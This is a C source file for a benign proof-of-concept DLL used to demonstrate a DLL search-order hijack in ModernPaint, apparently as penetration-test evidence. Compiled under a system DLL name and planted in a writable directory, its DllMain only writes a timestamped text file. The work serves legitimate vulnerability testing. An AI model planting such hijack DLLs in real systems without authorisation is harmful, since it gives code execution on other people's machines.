/*
 * dllhijack_marker.c  -  BENIGN proof-of-load marker for the ModernPaint
 * DLL-search-order hijack finding (modernpaint-DLL-HIJACK, CWE-427).
 *
 * This is NOT a payload. On PROCESS_ATTACH it does exactly one thing: write a
 * single timestamped text file recording that the application loaded a DLL
 * from a user-writable search directory. It then returns. No network, no
 * registry, no process spawning, no persistence - nothing else. Benign PoC
 * only (FINISH_MODERNPAINT.md gate: "the marker DLL writes a text file").
 *
 * It is compiled under one of the 26 system DLL names ModernPaint searches
 * for in its writable runtime dir (e.g. UxTheme.dll); then a human plants the
 * staged copy and relaunches the app. The proof file appearing + Process
 * Explorer showing the planted module loaded is the screenshot evidence.
 *
 * Win32 only (kernel32 + user32): no CRT, so DllMain stays minimal and safe
 * under loader lock. The output directory is a compile-time macro so the same
 * source serves any target's evidence workspace.
 *
 *   gcc -shared -O2 -s -o UxTheme.dll dllhijack_marker.c -luser32
 *       [-DPROOF_DIR="C:\\path\\to\\proof"]
 */

#define WIN32_LEAN_AND_MEAN
#include <windows.h>

/* Default proof location: the ModernPaint evidence workspace. Override with
 * -DPROOF_DIR=... at compile time for a different target/workspace. */
#ifndef PROOF_DIR
#define PROOF_DIR "C:\\TLI_OFFPST\\ModernPaint\\08_Vulnerability_Findings\\dll_hijack_proof"
#endif

static void write_proof(void)
{
    char dir[] = PROOF_DIR;
    char path[MAX_PATH];
    char module[MAX_PATH];
    char body[1024];
    SYSTEMTIME st;
    HANDLE h;
    DWORD written;
    int n;

    /* Make sure the proof directory exists (benign: a normal user folder). */
    CreateDirectoryA(dir, NULL);

    GetLocalTime(&st);
    /* dllhijack_proof_YYYYMMDD_HHMMSS.txt - unique per load, never overwrites. */
    wsprintfA(path, "%s\\dllhijack_proof_%04d%02d%02d_%02d%02d%02d.txt",
              dir, st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);

    module[0] = 0;
    GetModuleFileNameA(NULL, module, MAX_PATH);   /* host process image path */

    n = wsprintfA(body,
        "BENIGN VAPT DLL-HIJACK MARKER - proof of load, no payload.\r\n"
        "Finding: modernpaint-DLL-HIJACK (CWE-427, untrusted search path).\r\n"
        "Loaded at: %04d-%02d-%02d %02d:%02d:%02d (local)\r\n"
        "Into process: %s\r\n"
        "Process PID: %lu\r\n"
        "This file was written by a planted DLL the application loaded from a\r\n"
        "user-writable directory. It performs no other action.\r\n",
        st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond,
        module, (unsigned long)GetCurrentProcessId());

    h = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                    FILE_ATTRIBUTE_NORMAL, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        WriteFile(h, body, (DWORD)n, &written, NULL);
        CloseHandle(h);
    }
}

BOOL WINAPI DllMain(HINSTANCE inst, DWORD reason, LPVOID reserved)
{
    (void)inst; (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        write_proof();
    }
    return TRUE;
}
